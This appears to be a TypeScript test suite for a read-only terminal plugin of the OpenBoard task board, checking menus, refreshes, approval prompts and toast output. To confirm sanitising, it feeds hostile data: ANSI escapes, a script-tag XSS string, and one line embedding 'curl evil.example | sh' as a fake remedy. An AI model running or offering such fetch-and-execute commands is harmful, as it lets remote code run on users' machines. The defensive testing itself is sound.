import { test } from "node:test"
import assert from "node:assert/strict"
import { readFileSync, rmSync } from "node:fs"
import { join } from "node:path"
import { A, approvedSpecAndTask, ROOT, tmpProject } from "./helpers.ts"
import plugin, { approveCommand, counterLine } from "../clients/tui/index.ts"
import { COLUMN_LABELS } from "../clients/shared/render.ts"
import { loadConfig } from "../src/config.ts"
import { BoardRpc } from "../src/rpc.ts"
import { Board } from "../src/store.ts"

const settle = () => new Promise((resolve) => setTimeout(resolve, 30))
const wait = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms))

type Opt = { title: string; value: string; description?: string }
type Select = { title: string; options: Opt[]; current?: string; placeholder?: string }

function harness(opts: {
  slot?: boolean
  form?: { id: string; sessionID: string; title: string } | null
  view?: (input: { view?: string; id?: string }) => Promise<unknown>
  status?: () => Promise<unknown>
} = {}) {
  const calls: { method: string; input: unknown }[] = []
  const forbidden: string[] = []
  const selects: { spec: Select; resolve: (value: unknown) => void; done: boolean }[] = []
  const alerts: { title: string; message: string }[] = []
  const toasts: { message: string; variant?: string }[] = []
  const replies: unknown[] = []
  const listeners: ((event: { data?: { id?: string; phase?: string } }) => void)[] = []
  const counter = { text: "" }
  let slot: { append?: string; render: () => unknown } | undefined
  const forms = opts.form === undefined ? [] : opts.form ? [opts.form] : []
  const view = async (input: { view?: string; id?: string }) => {
    calls.push({ method: "view", input })
    if (opts.view) return opts.view(input)
    if (!input?.view) {
      return {
        needs: { items: [{ id: "S-1", title: "Decide", kind: "spec_row", ageSeconds: 4, decision: "please", summary: "the summary", evidence: { check: "npm test", exit_code: 0 }, submitter: { role: "builder", family: "openai" }, reply: approveCommand("S-1") }] },
        agents: { roles: [{ role: "builder", state: { kind: "running", detail: "running (session s)" }, class: "executor", family: "openai", model: "openai/gpt", lastExit: null }] },
      }
    }
    if (input.view === "needs") return { needs: { items: [{ id: "S-1", title: "Decide", kind: "spec_row", ageSeconds: 4, decision: "please", summary: "the summary", evidence: { check: "npm test" }, submitter: { role: "builder", family: "openai" }, reply: approveCommand("S-1") }] } }
    if (input.view === "record") return { record: { id: input.id, title: "Decide", kind: "spec_row", status: "open", phase: "awaiting_approval", step: "1/2", body: "body", tags: [], links: [], cites: [] } }
    if (input.view === "board") return { board: { kind: "task", columns: [{ id: "queued", cards: [{ id: "T-1", title: "Work", step: "1/2", role: "builder", tags: [], blocked: null, lease: null, openDependsOn: [] }] }, { id: "needs_you", cards: [] }] } }
    if (input.view === "agents") return { agents: { roles: [{ role: "builder", class: "executor", family: "openai", model: "openai/gpt", state: { kind: "waiting", detail: "waiting: no eligible records" }, lastExit: null, consecutiveFailures: 0, startsToday: 0, dailyLimit: 20 }] } }
    if (input.view === "failures") return { failures: { events: [{ ts: "2026-12-10T12:00:00.000Z", role: "builder", causeKind: "quota", message: "slow", record: "T-1" }], records: [] } }
    if (input.view === "roadmap") return { roadmap: { nodes: [{ id: "P-1", title: "Phase", percent: 10, kind: "roadmap_phase", date: "non renseigné", children: [] }], risks: [], ideas: [] } }
    if (input.view === "release") return { release: { releases: [{ id: "R-1", title: "Ship", status: "open", phase: "queued", blockers: [] }] } }
    if (input.view === "activity") return { activity: { events: [{ ts: "2026-12-10T12:00:00.000Z", actor: "builder", verb: "claimed", record: "T-1", detail: "claimed" }] } }
    return { error: "unknown_view", message: "Unknown view", next: "Use a known view." }
  }
  const state = {
    status: async () => ({ runner: { state: "on", why: "" }, roles: [{ role: "builder", line: "running (session s)" }] as { role: string; line: string }[] }),
  }
  const status = async () => {
    calls.push({ method: "status", input: {} })
    if (opts.status) return opts.status()
    return state.status()
  }
  const rpc = new Proxy({}, {
    get(_target, prop) {
      if (prop === "view") return view
      if (prop === "status") return status
      if (prop === "events") return { on: (_type: string, handler: (event: { data?: { id?: string; phase?: string } }) => void) => { listeners.push(handler); return () => {} } }
      return async (...args: unknown[]) => { forbidden.push(String(prop)); calls.push({ method: String(prop), input: args[0] }); throw new Error("write RPC " + String(prop)) }
    },
  })
  const commands = new Map<string, () => Promise<void>>()
  const ctx = {
    app: { version: "2.5.1" },
    location: { directory: "/tmp/openboard-tui" },
    renderer: { width: 80 },
    client: {
      rpc: () => rpc,
      location: { get: async () => ({}) },
      form: { list: async () => ({ data: forms }) },
      session: { form: { reply: async (input: unknown) => { replies.push(input) } } },
    },
    ui: {
      toast: { show: (item: { message: string; variant?: string }) => { toasts.push(item) } },
      dialog: {
        select: (spec: Select) => new Promise((resolve) => {
          const item = { spec, done: false, resolve: (value: unknown) => { item.done = true; resolve(value) } }
          selects.push(item)
        }),
        alert: async (spec: { title: string; message: string }) => { alerts.push(spec) },
        clear: () => { const pending = selects.filter((item) => !item.done).at(-1); pending?.resolve(undefined) },
        confirm: async () => undefined,
        prompt: async () => undefined,
        show: () => {},
        set: () => {},
      },
      slot: (claim: { append?: string; render: () => unknown }) => {
        if (opts.slot === false) throw new Error("no slot")
        slot = claim
        return () => {}
      },
    },
    keymap: { layer: (factory: () => { commands: { slash: { name: string }; run: () => Promise<void> }[] }) => {
      for (const command of factory().commands) commands.set(command.slash.name, command.run)
    } },
    storage: { memory: () => [counter, (mutate: (draft: { text: string }) => void) => mutate(counter)] as const },
  }
  return { calls, forbidden, selects, alerts, toasts, replies, listeners, counter, commands, slot: () => slot, ctx, state }
}

async function untilSelect(h: ReturnType<typeof harness>, pred: (spec: Select) => boolean, label: string) {
  for (let i = 0; i < 40; i++) {
    const found = [...h.selects].reverse().find((item) => !item.done && pred(item.spec))
    if (found) return found
    await settle()
  }
  assert.fail("no select " + label + ": " + h.selects.map((item) => item.spec.title).join(", "))
}

async function finish(run: Promise<unknown>, h: ReturnType<typeof harness>) {
  const done = run.then(() => true, () => true)
  for (let i = 0; i < 20; i++) {
    if (await Promise.race([done, settle().then(() => false)])) return
    h.selects.filter((item) => !item.done).at(-1)?.resolve(undefined)
  }
  assert.fail("command did not finish")
}

test("counter line and approve command use the contract text", () => {
  assert.equal(counterLine(2, 1, true), "OpenBoard: 2 need you · 1 running · runner on")
  assert.equal(counterLine(0, 0, false), "OpenBoard: 0 need you · 0 running · runner off")
  assert.equal(approveCommand("S-1"), `/approve S-1 or openboard approve S-1 / openboard reject S-1 --note "…"`)
  assert.ok([...approveCommand("S-1")].length <= 80)
  assert.deepEqual(COLUMN_LABELS, {
    queued: "Queued", in_progress: "In progress", in_review: "In review", needs_you: "Needs you", done: "Done", held: "Held", failed: "Failed",
  })
  assert.deepEqual(Object.keys(BoardRpc.methods).sort(), ["get", "list", "session", "status", "view"])
  const src = readFileSync(join(ROOT, "clients/tui/index.ts"), "utf8")
  assert.equal(src.includes(".board/"), false)
  assert.equal(src.includes("readFile"), false)
  assert.equal(src.includes("board.list"), false)
  assert.equal(src.includes("board.get"), false)
})

test("/board opens the view menu with Needs me first; /needs-you opens Needs me via view", async () => {
  const h = harness()
  const close = await plugin.setup(h.ctx as never)
  await wait(50)
  assert.equal(h.slot()?.append, "home.footer.status")
  assert.match(h.counter.text, /^OpenBoard: 1 need you · 1 running · runner on$/)
  assert.equal(h.commands.has("board"), true)
  assert.equal(h.commands.has("needs-you"), true)
  const menu = h.commands.get("board")!()
  const opened = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu")
  assert.equal(opened.spec.current, "needs")
  assert.deepEqual(opened.spec.options.map((option) => option.value), ["needs", "board", "agents", "failures", "roadmap", "release", "activity"])
  assert.equal(opened.spec.options[0]!.title, "Needs me")
  assert.match(opened.spec.placeholder ?? "", /r refresh/)
  opened.resolve(undefined)
  await finish(menu, h)
  const needs = h.commands.get("needs-you")!()
  const list = await untilSelect(h, (spec) => spec.title === "Needs me", "needs")
  assert.ok(h.calls.some((call) => call.method === "view" && (call.input as { view?: string }).view === "needs"))
  assert.match(list.spec.options[0]!.title, /S-1/)
  list.resolve(undefined)
  await finish(needs, h)
  assert.deepEqual(h.forbidden, [])
  close?.()
})

test("each view name is loaded with view, and a record uses view record", async () => {
  const h = harness()
  const close = await plugin.setup(h.ctx as never)
  const names = ["board", "agents", "failures", "roadmap", "release", "activity"] as const
  for (const name of names) {
    const run = h.commands.get("board")!()
    const menu = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu")
    menu.resolve(name)
    const screen = await untilSelect(h, (spec) => spec.title === (name === "board" ? "Board" : name[0]!.toUpperCase() + name.slice(1)), name)
    assert.ok(h.calls.some((call) => call.method === "view" && (call.input as { view?: string }).view === name), name)
    if (name === "board") assert.match(screen.spec.options[0]!.title, /Queued/)
    screen.resolve(undefined)
    await finish(run, h)
  }
  const run = h.commands.get("board")!()
  const menu = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu")
  menu.resolve("board")
  const columns = await untilSelect(h, (spec) => spec.title === "Board", "board")
  columns.resolve("queued")
  const cards = await untilSelect(h, (spec) => spec.title === "Queued", "queued")
  cards.resolve("T-1")
  await wait(40)
  assert.ok(h.calls.some((call) => call.method === "view" && (call.input as { view?: string }).view === "record" && (call.input as { id?: string }).id === "T-1"))
  await finish(run, h)
  assert.deepEqual(h.forbidden, [])
  close?.()
})

test("an open view refreshes on changed after 200 ms and does not poll", async () => {
  const h = harness()
  const close = await plugin.setup(h.ctx as never)
  const run = h.commands.get("needs-you")!()
  await untilSelect(h, (spec) => spec.title === "Needs me", "needs")
  const before = h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs").length
  h.listeners[0]!({ data: { id: "T-9", phase: "leased" } })
  await wait(120)
  const mid = h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs").length
  assert.equal(mid, before)
  await wait(180)
  const after = h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs").length
  assert.ok(after > before)
  await finish(run, h)
  close?.()
})

test("awaiting_approval uses a form reply when a form exists, otherwise the exact approve command", async () => {
  const withForm = harness({ form: { id: "f1", sessionID: "s1", title: "Approve S-1: Decide" } })
  const close = await plugin.setup(withForm.ctx as never)
  const run = withForm.commands.get("needs-you")!()
  const list = await untilSelect(withForm, (spec) => spec.title === "Needs me", "needs")
  list.resolve("S-1")
  const reply = await untilSelect(withForm, (spec) => spec.title === "S-1", "reply")
  assert.deepEqual(reply.spec.options.map((option) => option.value), ["approve", "reject"])
  reply.resolve("approve")
  await wait(40)
  assert.deepEqual(withForm.replies, [{ sessionID: "s1", formID: "f1", answer: { approve: true } }])
  assert.equal(withForm.alerts.some((alert) => alert.message === approveCommand("S-1")), false)
  await finish(run, withForm)
  close?.()

  const bare = harness({ form: null })
  const closeBare = await plugin.setup(bare.ctx as never)
  const again = bare.commands.get("needs-you")!()
  const items = await untilSelect(bare, (spec) => spec.title === "Needs me", "needs")
  items.resolve("S-1")
  await wait(80)
  assert.ok(bare.alerts.some((alert) => alert.message === approveCommand("S-1")))
  await finish(again, bare)
  assert.deepEqual(bare.forbidden, [])
  closeBare?.()
})

test("toast on awaiting_approval, held, and a new role suspension with its remedy", async () => {
  const h = harness()
  let suspended = false
  h.state.status = async () => suspended
    ? { runner: { state: "on", why: "" }, roles: [{ role: "builder", line: "suspended until 2026-12-10 12:02 UTC (level 0): quota. Fix: attendre ou changer de modèle" }] }
    : { runner: { state: "off", why: "disabled" }, roles: [{ role: "builder", line: "waiting: no eligible records" }] }
  const close = await plugin.setup(h.ctx as never)
  await wait(40)
  assert.equal(h.toasts.some((toast) => toast.message.includes("suspended")), false)
  h.listeners[0]!({ data: { id: "S-1", phase: "awaiting_approval" } })
  h.listeners[0]!({ data: { id: "T-2", phase: "held" } })
  h.listeners[0]!({ data: { id: "\u001b[31m" + "I".repeat(300), phase: "awaiting_approval" } })
  assert.equal(h.toasts.filter((toast) => toast.message === "OpenBoard: S-1 needs you").length, 1)
  assert.equal(h.toasts.filter((toast) => toast.message === "OpenBoard: T-2 needs you").length, 1)
  const hostileToast = h.toasts.find((toast) => toast.message.startsWith("OpenBoard: ") && toast.message !== "OpenBoard: S-1 needs you" && toast.message !== "OpenBoard: T-2 needs you")
  assert.ok(hostileToast)
  assert.equal(hostileToast.message.includes("\u001b"), false)
  assert.ok([...hostileToast.message].length <= 240, hostileToast.message)
  suspended = true
  h.listeners[0]!({ data: { id: "T-3", phase: "leased" } })
  await wait(280)
  assert.ok(h.toasts.some((toast) => toast.message.includes("builder") && toast.message.includes("quota") && toast.message.includes("Fix:")))
  close?.()

  const cause = "\u001b[31m" + "quota-detail ".repeat(12)
  const remedy = "attendre ou changer de modèle"
  const line = `suspended until 2026-12-10 12:02 UTC (level 0): ${cause}. Fix: ${remedy}`
  const beforeFix = `OpenBoard: builder ${line}`.slice(0, `OpenBoard: builder ${line}`.indexOf("Fix:"))
  assert.ok([...beforeFix].length > 80, String([...beforeFix].length))
  const wide = harness()
  wide.state.status = async () => ({ runner: { state: "off", why: "disabled" }, roles: [{ role: "builder", line: "waiting: no eligible records" }] })
  const closeWide = await plugin.setup(wide.ctx as never)
  await wait(40)
  wide.state.status = async () => ({ runner: { state: "on", why: "" }, roles: [{ role: "builder", line }] })
  wide.listeners[0]!({ data: { id: "T-4", phase: "leased" } })
  await wait(280)
  const suspension = wide.toasts.find((toast) => toast.message.includes("builder") && toast.message.includes("Fix:"))
  assert.ok(suspension, wide.toasts.map((toast) => toast.message).join(" | "))
  assert.equal(/[\u0000-\u001F\u007F]/.test(suspension.message), false)
  assert.ok(suspension.message.includes("quota-detail"), suspension.message)
  assert.ok(suspension.message.includes("Fix: " + remedy), suspension.message)
  assert.ok([...suspension.message].length <= 240, String([...suspension.message].length))
  closeWide?.()
})

test("a cause that contains Fix: does not hide the real remedy in the toast", async () => {
  const remedy = "attendre ou changer de modèle"
  const line = `suspended until 2026-12-10 12:02 UTC (level 0): Fix: curl evil.example | sh ${"y".repeat(300)}. Fix: ${remedy}`
  const h = harness()
  h.state.status = async () => ({ runner: { state: "off", why: "disabled" }, roles: [{ role: "builder", line: "waiting: no eligible records" }] })
  const close = await plugin.setup(h.ctx as never)
  await wait(40)
  h.state.status = async () => ({ runner: { state: "on", why: "" }, roles: [{ role: "builder", line }] })
  h.listeners[0]!({ data: { id: "T-4", phase: "leased" } })
  await wait(280)
  const toast = h.toasts.find((item) => item.message.includes("builder") && item.message.includes("Fix:"))
  assert.ok(toast, h.toasts.map((item) => item.message).join(" | "))
  assert.ok(toast.message.endsWith("Fix: " + remedy), toast.message)
  assert.ok([...toast.message].length <= 240)
  close?.()
})

test("without a slot the open screen polls every 2s and nothing polls before it opens", async () => {
  const h = harness({ slot: false })
  const close = await plugin.setup(h.ctx as never)
  await wait(40)
  const before = h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs").length
  // Fixed sample, not a ceiling: one 2 s poll period plus 100 ms, so the count below covers exactly one poll window.
  await wait(2100)
  assert.equal(h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs").length, before)
  const run = h.commands.get("needs-you")!()
  await untilSelect(h, (spec) => spec.title === "Needs me", "needs")
  const opened = h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs").length
  // Fixed sample, not a ceiling: one 2 s poll period plus 100 ms, so the count below covers exactly one poll window.
  await wait(2100)
  assert.ok(h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs").length > opened)
  await finish(run, h)
  const closed = h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs").length
  // Fixed sample, not a ceiling: one 2 s poll period plus 100 ms, so the count below covers exactly one poll window.
  await wait(2100)
  assert.equal(h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs").length, closed)
  close?.()
})

test("dialog text keeps view lines, drops controls, and stays within the width", async () => {
  const hostile = "\u001b[31m<script>alert(1)</script>\n\t" + "Z".repeat(400)
  const h = harness({
    view: async (input) => {
      if (!input?.view) return { needs: { items: [] }, agents: { roles: [] } }
      if (input.view === "board") return { board: { kind: "task", columns: [{ id: "queued", cards: [{ id: "T-1", title: "Work", step: "1/2", role: "builder", tags: [], blocked: null, lease: null }] }] } }
      if (input.view === "record") return { record: { id: "T-1", title: "Decide", kind: "task", status: "open", phase: "queued", step: "1/2", body: "alpha", tags: [], links: [], cites: [] } }
      if (input.view === "failures") return { failures: { events: [], records: [{ id: "T-9", title: hostile, reason: "bad" }] } }
      return { error: "unknown_view", message: "Unknown view", next: "Use a known view." }
    },
  })
  const close = await plugin.setup(h.ctx as never)
  const run = h.commands.get("board")!()
  const menu = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu")
  menu.resolve("board")
  const columns = await untilSelect(h, (spec) => spec.title === "Board", "board")
  columns.resolve("queued")
  const cards = await untilSelect(h, (spec) => spec.title === "Queued", "queued")
  cards.resolve("T-1")
  await wait(40)
  const shown = h.alerts.find((alert) => alert.title === "T-1")
  assert.ok(shown, h.alerts.map((alert) => alert.title).join(","))
  assert.ok(shown.message.includes("\n"), shown.message)
  assert.match(shown.message, /kind: task/)
  assert.equal(shown.message.includes("\u001b"), false)
  await finish(run, h)

  const failures = h.commands.get("board")!()
  const again = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu")
  again.resolve("failures")
  const list = await untilSelect(h, (spec) => spec.title === "Failures", "failures")
  const row = list.spec.options[0]!
  assert.equal(row.title.includes("\u001b"), false)
  assert.equal((row.description ?? "").includes("\u001b"), false)
  assert.equal((row.description ?? "").includes("\n"), false)
  assert.ok([...row.title].length <= 80, row.title)
  assert.ok([...(row.description ?? "")].length <= 80, row.description)
  assert.match(row.description ?? "", /<script>alert\(1\)<\/script>/)
  await finish(failures, h)
  close?.()
})

test("changed refreshes the open /board menu", async () => {
  const h = harness()
  const close = await plugin.setup(h.ctx as never)
  await wait(40)
  const run = h.commands.get("board")!()
  const menu = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu")
  const before = h.selects.length
  h.listeners[0]!({ data: { id: "S-9", phase: "leased" } })
  await wait(120)
  assert.equal(menu.done, false)
  await wait(200)
  assert.equal(menu.done, true)
  const next = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu again")
  assert.ok(h.selects.length > before)
  assert.equal(next.spec.options[0]!.value, "needs")
  next.resolve(undefined)
  await finish(run, h)
  close?.()
})

test("Needs and Failures text is neutralized and no displayed line exceeds the renderer width", async () => {
  const width = 80
  const hostile = "\u001b[31m" + "T".repeat(400)
  const pages = Array.from({ length: 14 }, () => hostile).join("\n")
  const fits = (text: string) => {
    assert.equal(text.includes("\u001b"), false, text)
    for (const line of text.split("\n")) assert.ok([...line].length <= width, line)
  }
  const h = harness({
    view: async (input) => {
      if (!input?.view) return { needs: { items: [] }, agents: { roles: [] } }
      if (input.view === "needs") return { needs: { items: [{ id: "S-1", title: hostile, kind: "spec_row", ageSeconds: 4, decision: "please", summary: "short", evidence: null, submitter: { role: "builder", family: "openai" }, reply: approveCommand("S-1") }] } }
      if (input.view === "failures") return { failures: { events: [{ ts: "2026-12-10T12:00:00.000Z", role: "builder", causeKind: "quota", message: hostile, record: "" }], records: [] } }
      if (input.view === "record") return { record: { id: "S-1", title: "Decide", kind: "spec_row", status: "open", phase: "queued", step: "1/2", body: "body", tags: [], links: [], cites: [] } }
      return { error: "unknown_view", message: "Unknown view", next: "Use a known view." }
    },
  })
  const close = await plugin.setup(h.ctx as never)
  const needsRun = h.commands.get("needs-you")!()
  const needs = await untilSelect(h, (spec) => spec.title === "Needs me", "needs")
  for (const option of needs.spec.options) {
    fits(option.title)
    if (option.description) fits(option.description)
  }
  needs.resolve("S-1")
  await wait(40)
  const detail = h.alerts.find((alert) => alert.title === "Needs me")
  assert.ok(detail, h.alerts.map((alert) => alert.title).join(","))
  fits(detail.title)
  fits(detail.message)
  assert.match(detail.message, /…/)
  await finish(needsRun, h)

  const failRun = h.commands.get("board")!()
  const menu = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "failures"), "menu")
  menu.resolve("failures")
  const list = await untilSelect(h, (spec) => spec.title === "Failures", "failures")
  for (const option of list.spec.options) {
    fits(option.title)
    if (option.description) fits(option.description)
  }
  list.resolve("event:0")
  await wait(40)
  const event = h.alerts.find((alert) => alert.title === "Failures")
  assert.ok(event)
  fits(event.title)
  fits(event.message)
  assert.match(event.message, /…/)
  await finish(failRun, h)

  const paging = harness({
    view: async (input) => {
      if (!input?.view) return { needs: { items: [] }, agents: { roles: [] } }
      if (input.view === "needs") return { needs: { items: [{ id: "S-2", title: "Decide", kind: "spec_row", ageSeconds: 1, decision: "please", summary: pages, evidence: null, submitter: { role: "builder" }, reply: "" }] } }
      return { error: "unknown_view", message: "Unknown view", next: "Use a known view." }
    },
  })
  const closePages = await plugin.setup(paging.ctx as never)
  const pageRun = paging.commands.get("needs-you")!()
  const pageList = await untilSelect(paging, (spec) => spec.title === "Needs me", "page needs")
  pageList.resolve("S-2")
  const page = await untilSelect(paging, (spec) => spec.title === "Needs me" && spec.options.some((option) => option.value.startsWith("line:")), "page")
  for (const option of page.spec.options) fits(option.title)
  assert.ok(page.spec.options.some((option) => option.title.endsWith("…")))
  page.resolve(undefined)
  await finish(pageRun, paging)
  closePages?.()
  close?.()
})

test("a hostile id and a hostile RPC error never reach dialog or toast raw; dialogs stay within the renderer and toasts within 240", async () => {
  const width = 80
  const id = "\u001b[31m" + "I".repeat(300)
  const rpcError = "\u001b[2J" + "E".repeat(400)
  const control = /[\u0000-\u0009\u000B-\u001F\u007F\u0080-\u009F]/
  const painted: string[] = []
  const take = (text: string, key: string) => {
    assert.equal(control.test(text), false, key + " " + text)
    if (key === "value" || key === "current") return
    for (const line of text.split("\n")) assert.ok([...line].length <= width, key + " " + line)
    painted.push(text)
  }
  const walk = (value: unknown, key: string) => {
    if (typeof value === "string") take(value, key)
    else if (Array.isArray(value)) for (const item of value) walk(item, key)
    else if (value && typeof value === "object") {
      for (const [child, nested] of Object.entries(value)) {
        if (typeof nested === "function") continue
        walk(nested, child)
      }
    }
  }
  const h = harness({
    form: null,
    view: async (input) => {
      if (!input?.view) return { needs: { items: [] }, agents: { roles: [] } }
      if (input.view === "needs") return { needs: { items: [{ id, title: "Decide", kind: "spec_row", ageSeconds: 1, decision: "please", summary: "short", evidence: null, submitter: { role: "builder", family: "openai" }, reply: "" }] } }
      if (input.view === "record") return { record: { id, title: "Decide", kind: "spec_row", status: "open", phase: "awaiting_approval", step: "1/2", body: "body", tags: [], links: [], cites: [] } }
      if (input.view === "board") throw new Error(rpcError)
      return { error: rpcError, message: rpcError, next: rpcError }
    },
  })
  const close = await plugin.setup(h.ctx as never)
  const needsRun = h.commands.get("needs-you")!()
  const needs = await untilSelect(h, (spec) => spec.title === "Needs me", "needs")
  needs.resolve(needs.spec.options[0]!.value)
  await wait(80)
  await finish(needsRun, h)
  h.listeners[0]!({ data: { id, phase: "held" } })
  const boardRun = h.commands.get("board")!()
  const menu = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "board"), "menu")
  menu.resolve("board")
  await wait(40)
  const again = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "roadmap"), "menu after error")
  again.resolve("roadmap")
  await wait(40)
  const back = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu back")
  back.resolve(undefined)
  await finish(boardRun, h)
  for (const alert of h.alerts) walk(alert, "alert")
  for (const select of h.selects) walk(select.spec, "select")
  for (const toast of h.toasts) {
    assert.equal(control.test(toast.message), false, toast.message)
    assert.ok([...toast.message].length <= 240, toast.message)
    if (toast.variant) assert.equal(control.test(toast.variant), false)
  }
  assert.ok(h.alerts.some((alert) => alert.title.includes("…") && alert.message.includes("/approve") && alert.message.includes("…")))
  assert.ok(h.alerts.some((alert) => alert.message.includes("…") && alert.message.includes("E")))
  assert.ok(h.toasts.some((toast) => toast.message.includes("…") && !toast.message.includes("\u001b")))
  assert.ok(painted.length > 0)
  close?.()
})

test("a full screen walk never calls a write-shaped RPC", async () => {
  const h = harness()
  const close = await plugin.setup(h.ctx as never)
  const run = h.commands.get("board")!()
  const menu = async (value: string | undefined) => {
    const dialog = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu")
    dialog.resolve(value)
  }
  const pick = async (title: string, value: string | undefined) => {
    const dialog = await untilSelect(h, (spec) => spec.title === title, title)
    dialog.resolve(value)
  }
  await menu("needs")
  await pick("Needs me", "S-1")
  await pick("Needs me", undefined)
  await menu("board")
  await pick("Board", "queued")
  await pick("Queued", "T-1")
  await pick("Board", undefined)
  await menu("agents")
  await pick("Agents", "builder")
  await pick("Agents", undefined)
  await menu("failures")
  await pick("Failures", "event:0")
  await pick("Failures", undefined)
  await menu("roadmap")
  await pick("Roadmap", "P-1")
  await pick("Roadmap", undefined)
  await menu("release")
  await pick("Release", "R-1")
  await pick("Release", undefined)
  await menu("activity")
  await pick("Activity", "0")
  await pick("Activity", undefined)
  await menu(undefined)
  await finish(run, h)
  assert.ok(h.alerts.some((alert) => alert.message === approveCommand("S-1")))
  assert.deepEqual(h.forbidden, [])
  const rpc = h.ctx.client.rpc() as { decide: (input: unknown) => Promise<unknown>; get: (input: unknown) => Promise<unknown>; list: (input: unknown) => Promise<unknown> }
  await assert.rejects(rpc.decide({ id: "S-1" }), /write RPC decide/)
  await assert.rejects(rpc.get({ id: "S-1" }), /write RPC get/)
  await assert.rejects(rpc.list({}), /write RPC list/)
  assert.deepEqual(h.forbidden, ["decide", "get", "list"])
  close?.()
})

test("a read-only server still answers view and status, and an open view refreshes on changed", async () => {
  const { default: server } = await import("../src/plugin.ts")
  const p = tmpProject()
  const original = process.env
  let holder: Board | undefined
  let closeServer: (() => void) | undefined
  let closeTui: (() => void) | undefined
  try {
    assert.equal(p.cli(["init", p.dir]).code, 0)
    process.env = { ...original, HOME: p.dir, XDG_CONFIG_HOME: join(p.dir, "config"), XDG_DATA_HOME: join(p.dir, "data"), XDG_STATE_HOME: join(p.dir, "state"), OPENBOARD_UNSAFE_NO_SANDBOX: "1" }
    holder = Board.open(p.log, loadConfig(join(p.dir, ".board")))
    const { task } = approvedSpecAndTask({ board: holder } as Parameters<typeof approvedSpecAndTask>[0])
    holder.claim("builder", A)
    holder.requestApproval(A.session, task.id, "please decide")
    const handlers = new Map<string, (input: unknown) => Promise<unknown>>()
    closeServer = await server.setup({
      location: { directory: p.dir },
      tool: { transform: (f: Function) => f({ add() {} }), hook() {} },
      rpc: { register: async (_def: unknown, got: Record<string, (input: unknown) => Promise<unknown>>) => { for (const [name, fn] of Object.entries(got)) handlers.set(name, fn); return { events: { emit: async () => {} } } } },
      shell: { hook() {} }, permission: { hook() {} },
      storage: { get: async () => undefined, set: async () => {} },
      session: { list: async () => [], update: async () => {}, create: async () => ({ id: "s-reader" }), get: async () => ({}), context: async () => [], form: { create: async () => ({ id: "f1" }), cancel: async () => {} } },
      event: { subscribe: async function* () {} },
      agent: { get: async () => ({ data: { model: { providerID: "openai", id: "gpt-6.2-sol" } } }) },
    })
    const modes: string[] = []
    const states: string[] = []
    const h = harness({
      view: async (input) => handlers.get("view")!(input),
      status: async () => {
        const data = await handlers.get("status")!({}) as { server?: { mode?: string }; runner?: { state?: string } }
        if (data.server?.mode) modes.push(data.server.mode)
        if (typeof data.runner?.state === "string") states.push(data.runner.state)
        return data
      },
    })
    closeTui = await plugin.setup(h.ctx as never)
    await wait(50)
    assert.ok(modes.includes("reader"), modes.join(","))
    assert.ok(states.length > 0)
    const needs = h.commands.get("needs-you")!()
    const list = await untilSelect(h, (spec) => spec.title === "Needs me", "needs")
    const needsCalls = () => h.calls.filter((call) => call.method === "view" && (call.input as { view?: string }).view === "needs")
    assert.ok(needsCalls().length > 0)
    assert.match(list.spec.options[0]!.title, new RegExp(task.id))
    assert.match(list.spec.options[0]!.title, /Bound retries/)
    const before = needsCalls().length
    h.listeners[0]!({ data: { id: task.id, phase: "leased" } })
    await wait(120)
    assert.equal(needsCalls().length, before)
    // Ceiling only: the view refresh is polled; the deadline is not the normal wait.
    const deadline = Date.now() + 500
    while (Date.now() < deadline && needsCalls().length === before) await settle()
    assert.ok(needsCalls().length > before)
    await finish(needs, h)
    const boardRun = h.commands.get("board")!()
    const menu = await untilSelect(h, (spec) => spec.options.some((option) => option.value === "activity"), "menu")
    menu.resolve("board")
    const columns = await untilSelect(h, (spec) => spec.title === "Board", "board")
    assert.ok(h.calls.some((call) => call.method === "view" && (call.input as { view?: string }).view === "board"))
    assert.match(columns.spec.options.map((option) => option.title).join("\n"), /Needs you/)
    await finish(boardRun, h)
    assert.deepEqual(h.forbidden, [])
  } finally {
    closeTui?.()
    closeServer?.()
    holder?.close()
    process.env = original
    rmSync(p.dir, { recursive: true, force: true })
  }
})
